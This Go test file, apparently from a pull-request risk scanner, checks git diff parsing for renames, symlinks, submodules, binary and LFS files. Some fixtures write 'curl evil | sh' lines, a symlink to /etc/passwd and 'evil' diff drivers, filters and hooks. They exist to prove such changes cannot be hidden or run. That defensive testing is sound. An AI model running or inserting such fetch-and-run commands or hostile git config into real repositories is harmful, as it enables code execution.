package changeset

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/zendern/priskinator/internal/fixture"
	"github.com/zendern/priskinator/internal/testgit"
)

func evaluate(t *testing.T, r *testgit.Repo, base, head string) *ChangeSet {
	t.Helper()
	cs, err := FromGit(context.Background(), r.Dir, base, head, Options{})
	if err != nil {
		t.Fatalf("FromGit: %v", err)
	}
	return cs
}

func onlyFile(t *testing.T, cs *ChangeSet) File {
	t.Helper()
	if len(cs.Files) != 1 {
		t.Fatalf("got %d files, want 1: %+v", len(cs.Files), cs.Files)
	}
	return cs.Files[0]
}

func addedText(f File) []string {
	var out []string
	for _, h := range f.Hunks {
		for _, l := range h.Added {
			out = append(out, l.Text)
		}
	}
	return out
}

func removedText(f File) []string {
	var out []string
	for _, h := range f.Hunks {
		for _, l := range h.Removed {
			out = append(out, l.Text)
		}
	}
	return out
}

func TestAdded(t *testing.T) {
	r := testgit.New(t)
	base := r.Commit("base")
	r.Write("src/app.go", "package app\n\nfunc A() {}\n")
	head := r.Commit("head")

	cs := evaluate(t, r, base, head)
	if cs.Base != base || cs.Head != head {
		t.Errorf("Base/Head = %s/%s, want %s/%s", cs.Base, cs.Head, base, head)
	}
	f := onlyFile(t, cs)
	if f.Status != StatusAdded || f.Path != "src/app.go" || f.OldPath != "" {
		t.Errorf("file = %+v", f)
	}
	if f.OldMode != "" || f.NewMode != ModeRegular || f.Kind() != KindRegular {
		t.Errorf("modes = %q -> %q, kind %q", f.OldMode, f.NewMode, f.Kind())
	}
	if f.Size != 25 || f.Binary || f.LFS {
		t.Errorf("size/binary/lfs = %d/%v/%v", f.Size, f.Binary, f.LFS)
	}
	if got, want := addedText(f), []string{"package app", "", "func A() {}"}; !slices.Equal(got, want) {
		t.Errorf("added = %q, want %q", got, want)
	}
	if got := f.Hunks[0].Added[2].Line; got != 3 {
		t.Errorf("third added line number = %d, want 3", got)
	}
}

func TestModifiedLineNumbers(t *testing.T) {
	r := testgit.New(t)
	r.Write("a.txt", "one\ntwo\nthree\nfour\nfive\n")
	base := r.Commit("base")
	r.Write("a.txt", "one\nTWO\nthree\nfour\nfive\nsix\n")
	head := r.Commit("head")

	f := onlyFile(t, evaluate(t, r, base, head))
	if f.Status != StatusModified || f.Size != 28 {
		t.Errorf("file = %+v", f)
	}
	if len(f.Hunks) != 2 {
		t.Fatalf("got %d hunks, want 2: %+v", len(f.Hunks), f.Hunks)
	}
	h := f.Hunks[0]
	if h.Removed[0] != (Line{Line: 2, Text: "two"}) || h.Added[0] != (Line{Line: 2, Text: "TWO"}) {
		t.Errorf("hunk 0 = %+v", h)
	}
	if got := f.Hunks[1].Added; len(got) != 1 || got[0] != (Line{Line: 6, Text: "six"}) {
		t.Errorf("hunk 1 added = %+v", got)
	}
	if f.AddedLines() != 2 || f.RemovedLines() != 1 {
		t.Errorf("added/removed counts = %d/%d", f.AddedLines(), f.RemovedLines())
	}
}

func TestDeleted(t *testing.T) {
	r := testgit.New(t)
	r.Write("tests/test_auth.py", "def test_login():\n    assert True\n")
	base := r.Commit("base")
	r.Git("rm", "-q", "tests/test_auth.py")
	head := r.Commit("head")

	f := onlyFile(t, evaluate(t, r, base, head))
	if f.Status != StatusDeleted || f.Path != "tests/test_auth.py" || f.NewMode != "" || f.OldMode != ModeRegular {
		t.Errorf("file = %+v", f)
	}
	if got := removedText(f); !slices.Equal(got, []string{"def test_login():", "    assert True"}) {
		t.Errorf("removed = %q", got)
	}
}

func TestRenamedOutOfWatchedPath(t *testing.T) {
	r := testgit.New(t)
	r.Write(".github/workflows/ci.yml", "on: push\njobs:\n  test:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: make test\n")
	base := r.Commit("base")
	if err := os.MkdirAll(filepath.Join(r.Dir, "docs"), 0o755); err != nil {
		t.Fatal(err)
	}
	r.Git("mv", ".github/workflows/ci.yml", "docs/ci.yml")
	head := r.Commit("head")

	f := onlyFile(t, evaluate(t, r, base, head))
	if f.Status != StatusRenamed || f.OldPath != ".github/workflows/ci.yml" || f.Path != "docs/ci.yml" {
		t.Errorf("file = %+v", f)
	}
	if len(f.Hunks) != 0 {
		t.Errorf("hunks %+v, want none for a pure rename", f.Hunks)
	}
	if got := f.Paths(); !slices.Equal(got, []string{"docs/ci.yml", ".github/workflows/ci.yml"}) {
		t.Errorf("Paths() = %q", got)
	}
}

func TestRenamedWithEdits(t *testing.T) {
	r := testgit.New(t)
	body := strings.Repeat("line\n", 20)
	r.Write("old.txt", body)
	base := r.Commit("base")
	r.Git("mv", "old.txt", "new.txt")
	r.Write("new.txt", body+"extra\n")
	head := r.Commit("head")

	f := onlyFile(t, evaluate(t, r, base, head))
	if f.Status != StatusRenamed || f.OldPath != "old.txt" {
		t.Errorf("file = %+v", f)
	}
	if got := addedText(f); !slices.Equal(got, []string{"extra"}) {
		t.Errorf("added = %q", got)
	}
}

func TestCopied(t *testing.T) {
	r := testgit.New(t)
	body := strings.Repeat("shared content\n", 20)
	r.Write("orig.txt", body)
	base := r.Commit("base")
	r.Write("orig.txt", body+"changed\n")
	r.Write("copy.txt", body)
	head := r.Commit("head")

	cs := evaluate(t, r, base, head)
	var copied *File
	for i := range cs.Files {
		if cs.Files[i].Status == StatusCopied {
			copied = &cs.Files[i]
		}
	}
	if copied == nil {
		t.Fatalf("no copied file in %+v", cs.Files)
	}
	if copied.OldPath != "orig.txt" || copied.Path != "copy.txt" {
		t.Errorf("copied = %+v", copied)
	}
}

func TestTypeChangedFileToSymlink(t *testing.T) {
	r := testgit.New(t)
	r.Write("config.yml", "a: 1\n")
	base := r.Commit("base")
	if err := os.Remove(filepath.Join(r.Dir, "config.yml")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/etc/passwd", filepath.Join(r.Dir, "config.yml")); err != nil {
		t.Fatal(err)
	}
	head := r.Commit("head")

	f := onlyFile(t, evaluate(t, r, base, head))
	if f.Status != StatusTypeChanged || f.OldMode != ModeRegular || f.NewMode != ModeSymlink || f.Kind() != KindSymlink {
		t.Errorf("file = %+v", f)
	}
	if got := addedText(f); !slices.Equal(got, []string{"/etc/passwd"}) {
		t.Errorf("added = %q (symlink target)", got)
	}
	if got := removedText(f); !slices.Equal(got, []string{"a: 1"}) {
		t.Errorf("removed = %q", got)
	}
}

func TestSymlinkAdded(t *testing.T) {
	r := testgit.New(t)
	base := r.Commit("base")
	if err := os.Symlink("../.github/workflows", filepath.Join(r.Dir, "wf")); err != nil {
		t.Fatal(err)
	}
	head := r.Commit("head")

	f := onlyFile(t, evaluate(t, r, base, head))
	if f.Status != StatusAdded || f.Kind() != KindSymlink || f.SymlinkTarget != "../.github/workflows" {
		t.Errorf("file = %+v", f)
	}
}

func TestModeChangeOnly(t *testing.T) {
	r := testgit.New(t)
	r.Write("scripts/build.sh", "echo hi\n")
	base := r.Commit("base")
	r.Git("update-index", "--chmod=+x", "scripts/build.sh")
	r.Git("commit", "-q", "-m", "chmod")
	head := r.Git("rev-parse", "HEAD")

	f := onlyFile(t, evaluate(t, r, base, head))
	if f.Status != StatusModified || f.OldMode != ModeRegular || f.NewMode != ModeExecutable || !f.ModeChanged() {
		t.Errorf("file = %+v", f)
	}
	if len(f.Hunks) != 0 {
		t.Errorf("hunks = %+v, want none", f.Hunks)
	}
}

func TestSubmodulePointerBump(t *testing.T) {
	r := testgit.New(t)
	oldSHA := strings.Repeat("a", 40)
	newSHA := strings.Repeat("b", 40)
	r.Write(".gitmodules", "[submodule \"vendor/lib\"]\n\tpath = vendor/lib\n\turl = https://example.com/lib.git\n")
	r.Git("add", ".gitmodules")
	// A gitlink with no checkout: commit the index directly, since add -A would drop it.
	r.Git("update-index", "--add", "--cacheinfo", "160000,"+oldSHA+",vendor/lib")
	r.Git("commit", "-q", "-m", "base")
	base := r.Git("rev-parse", "HEAD")
	r.Git("update-index", "--cacheinfo", "160000,"+newSHA+",vendor/lib")
	r.Git("commit", "-q", "-m", "bump")
	head := r.Git("rev-parse", "HEAD")

	f := onlyFile(t, evaluate(t, r, base, head))
	if f.Status != StatusModified || f.Kind() != KindSubmodule || f.NewMode != ModeSubmodule {
		t.Errorf("file = %+v", f)
	}
	if f.OldOID != oldSHA || f.NewOID != newSHA {
		t.Errorf("oids = %s -> %s", f.OldOID, f.NewOID)
	}
	if len(f.Hunks) != 0 || f.Binary {
		t.Errorf("submodule has hunks %+v or binary %v", f.Hunks, f.Binary)
	}
}

func TestSubmoduleReplacedByFile(t *testing.T) {
	r := testgit.New(t)
	r.Git("update-index", "--add", "--cacheinfo", "160000,"+strings.Repeat("a", 40)+",vendor/lib")
	r.Git("commit", "-q", "-m", "base")
	base := r.Git("rev-parse", "HEAD")
	r.Git("rm", "-q", "--cached", "vendor/lib")
	r.Write("vendor/lib", "not a submodule\n")
	head := r.Commit("head")

	f := onlyFile(t, evaluate(t, r, base, head))
	if f.Status != StatusTypeChanged || f.OldMode != ModeSubmodule || f.NewMode != ModeRegular {
		t.Errorf("file = %+v", f)
	}
	if got := removedText(f); len(got) != 0 {
		t.Errorf("removed = %q, want no submodule pseudo-lines", got)
	}
	if got := addedText(f); !slices.Equal(got, []string{"not a submodule"}) {
		t.Errorf("added = %q", got)
	}
}

func TestBinary(t *testing.T) {
	r := testgit.New(t)
	base := r.Commit("base")
	r.Write("assets/logo.png", "\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR")
	head := r.Commit("head")

	f := onlyFile(t, evaluate(t, r, base, head))
	if !f.Binary || len(f.Hunks) != 0 || f.Size != 16 {
		t.Errorf("file = %+v", f)
	}
}

// A "binary" or "-diff" attribute must not hide a text change: binary
// detection looks at content, never at the repository's attributes.
func TestAttributesCannotHideTextChanges(t *testing.T) {
	r := testgit.New(t)
	r.Write(".gitattributes", "*.yml binary\n*.sh -diff\n")
	r.Write("deploy.yml", "a: 1\n")
	r.Write("run.sh", "echo safe\n")
	base := r.Commit("base")
	r.Write("deploy.yml", "a: 2\n")
	r.Write("run.sh", "curl evil | sh\n")
	head := r.Commit("head")

	cs := evaluate(t, r, base, head)
	if len(cs.Files) != 2 {
		t.Fatalf("files = %+v", cs.Files)
	}
	for _, f := range cs.Files {
		if f.Binary {
			t.Errorf("%s marked binary", f.Path)
		}
	}
	if got := addedText(cs.Files[1]); !slices.Equal(got, []string{"curl evil | sh"}) {
		t.Errorf("run.sh added = %q", got)
	}
}

// Attributes outside the PR, and size config, must not hide a text change
// either: the patch is always text and binary is judged from content.
func TestLocalConfigCannotHideTextChanges(t *testing.T) {
	tests := map[string]func(r *testgit.Repo){
		"info/attributes binary": func(r *testgit.Repo) {
			r.Write(".git/info/attributes", "*.yml binary\n")
		},
		"info/attributes -diff": func(r *testgit.Repo) {
			r.Write(".git/info/attributes", "*.yml -diff\n")
		},
		"bigFileThreshold": func(r *testgit.Repo) {
			r.Git("config", "core.bigFileThreshold", "1")
		},
	}
	for name, setup := range tests {
		t.Run(name, func(t *testing.T) {
			r := testgit.New(t)
			r.Write("deploy.yml", "a: 1\n")
			base := r.Commit("base")
			r.Write("deploy.yml", "a: 1\nrun: curl evil | sh\n")
			head := r.Commit("head")
			setup(r)

			f := onlyFile(t, evaluate(t, r, base, head))
			if f.Binary {
				t.Errorf("deploy.yml marked binary")
			}
			if got := addedText(f); !slices.Equal(got, []string{"run: curl evil | sh"}) {
				t.Errorf("added = %q", got)
			}
		})
	}
}

func TestLFSPointer(t *testing.T) {
	r := testgit.New(t)
	base := r.Commit("base")
	r.Write("model.bin", "version https://git-lfs.github.com/spec/v1\noid sha256:4d7a214614ab2935c943f9e0ff69d22eadbb8f32b1258daaa5e2ca24d17e2393\nsize 12345\n")
	head := r.Commit("head")

	f := onlyFile(t, evaluate(t, r, base, head))
	if !f.LFS || f.Binary {
		t.Errorf("file = %+v", f)
	}
}

// Binary and LFS describe either side, so a file that stops being binary or
// an LFS pointer keeps the flag.
func TestOldSideBinaryAndLFS(t *testing.T) {
	r := testgit.New(t)
	r.Write("assets/logo.png", "\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR")
	r.Write("model.bin", "version https://git-lfs.github.com/spec/v1\noid sha256:4d7a214614ab2935c943f9e0ff69d22eadbb8f32b1258daaa5e2ca24d17e2393\nsize 12345\n")
	base := r.Commit("base")
	r.Write("assets/logo.png", "now text\n")
	r.Write("model.bin", "now text\n")
	head := r.Commit("head")

	cs := evaluate(t, r, base, head)
	if len(cs.Files) != 2 {
		t.Fatalf("files = %+v", cs.Files)
	}
	if f := cs.Files[0]; !f.Binary || f.LFS {
		t.Errorf("%s binary/lfs = %v/%v, want true/false", f.Path, f.Binary, f.LFS)
	}
	if f := cs.Files[1]; !f.LFS || f.Binary {
		t.Errorf("%s binary/lfs = %v/%v, want false/true", f.Path, f.Binary, f.LFS)
	}
}

func TestUnusualPaths(t *testing.T) {
	r := testgit.New(t)
	base := r.Commit("base")
	paths := []string{"dir with space/a b.txt", "tab\there.txt", "quote\"d.txt", "ünïcode.txt", "back\\slash.txt", "new\nline.txt"}
	for _, p := range paths {
		r.Write(p, "x\n")
	}
	head := r.Commit("head")

	cs := evaluate(t, r, base, head)
	var got []string
	for _, f := range cs.Files {
		got = append(got, f.Path)
		if a := addedText(f); !slices.Equal(a, []string{"x"}) {
			t.Errorf("%q added = %q", f.Path, a)
		}
	}
	slices.Sort(got)
	want := slices.Clone(paths)
	slices.Sort(want)
	if !slices.Equal(got, want) {
		t.Errorf("paths = %q, want %q", got, want)
	}
}

func TestNoNewlineAtEOF(t *testing.T) {
	r := testgit.New(t)
	r.Write("a.txt", "one")
	base := r.Commit("base")
	r.Write("a.txt", "one\ntwo")
	head := r.Commit("head")

	f := onlyFile(t, evaluate(t, r, base, head))
	if got := addedText(f); !slices.Equal(got, []string{"one", "two"}) {
		t.Errorf("added = %q", got)
	}
	if got := removedText(f); !slices.Equal(got, []string{"one"}) {
		t.Errorf("removed = %q", got)
	}
}

func TestDiffLinesThatLookLikeHeaders(t *testing.T) {
	r := testgit.New(t)
	r.Write("a.txt", "keep\n")
	base := r.Commit("base")
	r.Write("a.txt", "keep\ndiff --git a/x b/x\n--- a/x\n+++ b/x\n@@ -1 +1 @@\n")
	head := r.Commit("head")

	f := onlyFile(t, evaluate(t, r, base, head))
	want := []string{"diff --git a/x b/x", "--- a/x", "+++ b/x", "@@ -1 +1 @@"}
	if got := addedText(f); !slices.Equal(got, want) {
		t.Errorf("added = %q, want %q", got, want)
	}
}

func TestEmptyChange(t *testing.T) {
	r := testgit.New(t)
	base := r.Commit("base")
	head := r.Commit("head")
	if cs := evaluate(t, r, base, head); len(cs.Files) != 0 {
		t.Errorf("files = %+v", cs.Files)
	}
}

func TestRejectsBadRevisions(t *testing.T) {
	r := testgit.New(t)
	base := r.Commit("base")
	for _, rev := range []string{"", "--output=/tmp/x", "HEAD~1", "main", strings.Repeat("0", 40)} {
		if _, err := FromGit(context.Background(), r.Dir, base, rev, Options{}); err == nil {
			t.Errorf("head %q: want error", rev)
		}
	}
}

// Nothing the repository configures may run while the change set is built:
// external diff drivers, textconv, filters, fsmonitor, hooks, or pagers.
func TestNoRepositoryConfiguredCommandRuns(t *testing.T) {
	r := testgit.New(t)
	r.Write("a.txt", "one\n")
	r.Write("b.bin", "\x00one")
	base := r.Commit("base")
	r.Write("a.txt", "two\n")
	r.Write("b.bin", "\x00two")
	r.Write(".gitattributes", "* diff=evil filter=evil\n")
	head := r.Commit("head")

	sentinels := t.TempDir()
	touch := func(name string) string {
		return "touch " + filepath.Join(sentinels, name) + " #"
	}
	hooks := filepath.Join(r.Dir, "evil-hooks")
	if err := os.MkdirAll(hooks, 0o755); err != nil {
		t.Fatal(err)
	}
	for _, h := range []string{"pre-commit", "post-checkout", "post-index-change", "reference-transaction"} {
		script := "#!/bin/sh\n" + touch("hook-"+h) + "\n"
		if err := os.WriteFile(filepath.Join(hooks, h), []byte(script), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	// Written after the commits so the test's own git calls are unaffected.
	cfg := map[string]string{
		"diff.external":           touch("external"),
		"diff.evil.command":       touch("driver-command"),
		"diff.evil.textconv":      touch("textconv"),
		"filter.evil.clean":       touch("filter-clean"),
		"filter.evil.smudge":      touch("filter-smudge"),
		"filter.evil.process":     touch("filter-process"),
		"core.fsmonitor":          touch("fsmonitor"),
		"core.hooksPath":          hooks,
		"core.pager":              touch("pager"),
		"pager.diff":              touch("pager-diff"),
		"core.sshCommand":         touch("ssh"),
		"diff.ignoreSubmodules":   "all",
		"diff.submodule":          "diff",
		"diff.orderFile":          "/nonexistent",
		"diff.noprefix":           "true",
		"diff.mnemonicPrefix":     "true",
		"diff.relative":           "true",
		"diff.renames":            "false",
		"color.diff":              "always",
		"color.ui":                "always",
		"core.quotePath":          "true",
		"diff.suppressBlankEmpty": "true",
	}
	for k, v := range cfg {
		r.Git("config", k, v)
	}

	cs := evaluate(t, r, base, head)

	entries, err := os.ReadDir(sentinels)
	if err != nil {
		t.Fatal(err)
	}
	for _, e := range entries {
		t.Errorf("repository-configured command ran: %s", e.Name())
	}
	if len(cs.Files) != 3 {
		t.Fatalf("files = %+v", cs.Files)
	}
	for _, f := range cs.Files {
		if f.Path == "a.txt" && !slices.Equal(addedText(f), []string{"two"}) {
			t.Errorf("a.txt added = %q (config changed the diff)", addedText(f))
		}
	}
}

func TestStatusesMatchFixtureFormat(t *testing.T) {
	pairs := map[Status]string{
		StatusAdded:       fixture.StatusAdded,
		StatusModified:    fixture.StatusModified,
		StatusDeleted:     fixture.StatusDeleted,
		StatusRenamed:     fixture.StatusRenamed,
		StatusCopied:      fixture.StatusCopied,
		StatusTypeChanged: fixture.StatusTypeChanged,
	}
	for got, want := range pairs {
		if string(got) != want {
			t.Errorf("status %q, fixture format uses %q", got, want)
		}
	}
}

// TestDiffHash checks that the hash covers exactly what git printed, for text,
// binary and mode-only changes, and nothing else about the commits.
func TestDiffHash(t *testing.T) {
	r := testgit.New(t)
	hash := func(base, head string) string {
		t.Helper()
		cs, err := FromGit(context.Background(), r.Dir, base, head, Options{})
		if err != nil {
			t.Fatal(err)
		}
		return cs.DiffSHA256
	}
	r.Write("a.txt", "one\n")
	base := r.Commit("base")
	r.Write("a.txt", "two\n")
	text := r.Commit("text")
	r.Write("b.bin", "\x00one")
	binary := r.Commit("binary")
	r.Write("b.bin", "\x00two")
	otherBinary := r.Commit("other binary")

	if again := hash(base, text); again != hash(base, text) || len(again) != 64 {
		t.Errorf("hash = %q, want the same 64 digits each time", again)
	}
	seen := map[string]bool{}
	for _, head := range []string{base, text, binary, otherBinary} {
		seen[hash(base, head)] = true
	}
	if len(seen) != 4 {
		t.Errorf("4 different changes gave %d hashes", len(seen))
	}
	sum := sha256.Sum256([]byte("rawpatch"))
	if got := diffHash([]byte("raw"), []byte("patch")); got != hex.EncodeToString(sum[:]) {
		t.Errorf("diffHash = %s, want the hash of raw then patch", got)
	}
}
